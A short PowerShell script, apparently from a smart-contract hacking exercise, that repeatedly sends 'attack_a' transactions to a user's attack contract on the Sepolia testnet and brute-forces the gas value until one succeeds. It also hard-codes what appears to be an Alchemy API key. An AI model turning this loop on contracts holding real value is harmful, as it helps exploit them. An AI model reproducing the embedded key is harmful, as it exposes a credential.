# --- 1. Configure your variables ---
$rpcUrl = "https://eth-sepolia.g.alchemy.com/v2/ukIlrwMQTs0XYq3WUo5Ep"
# (我修复了这里的空格)
$contractAddress = "0x58e69F70c26Db0700C0Fb87a7ADf74eBD2a7add6" # Your attack contract address
$accountName = "a"
$passwordFile = "pass.txt" # Your password file path

# --- 2. Configure Gas loop range ---
$startGas = 24573
$endGas = 25050 

Write-Host "Starting Gas search on Sepolia... (Range: $startGas to $endGas)" -ForegroundColor Yellow

# --- 3. Loop ---
for ($gasAmount = $startGas; $gasAmount -le $endGas; $gasAmount++) {
    
    Write-Host "Trying Gas: $gasAmount ..." -NoNewline
    
    # --- 这是唯一的修改 ---
    # 直接运行 "原始命令"，并捕获所有输出 (*>&1)
    # 替换掉了之前有问题的 $command 和 powershell -Command
    $output = & cast send $contractAddress "attack_a(uint256)" $gasAmount --rpc-url $rpcUrl --account $accountName --password-file $passwordFile *>&1
    
    # Check output (这部分不变)
    if ($output -match "execution reverted") {
        # Failed, continue to next iteration
        Write-Host " -> Failed (Reverted)" -ForegroundColor Red
    }
    elseif ($output -match "transactionHash") {
        # Success!
        Write-Host " -> !!! Success !!!" -ForegroundColor Green
        Write-Host "Found Gas: $gasAmount" -ForegroundColor Green
        Write-Host $output
        break # Exit loop
    }
    else {
        # Other unknown error
        Write-Host " -> Unknown error occurred:" -ForegroundColor Magenta
        Write-Host $output
    }
}

Write-Host "Script execution completed."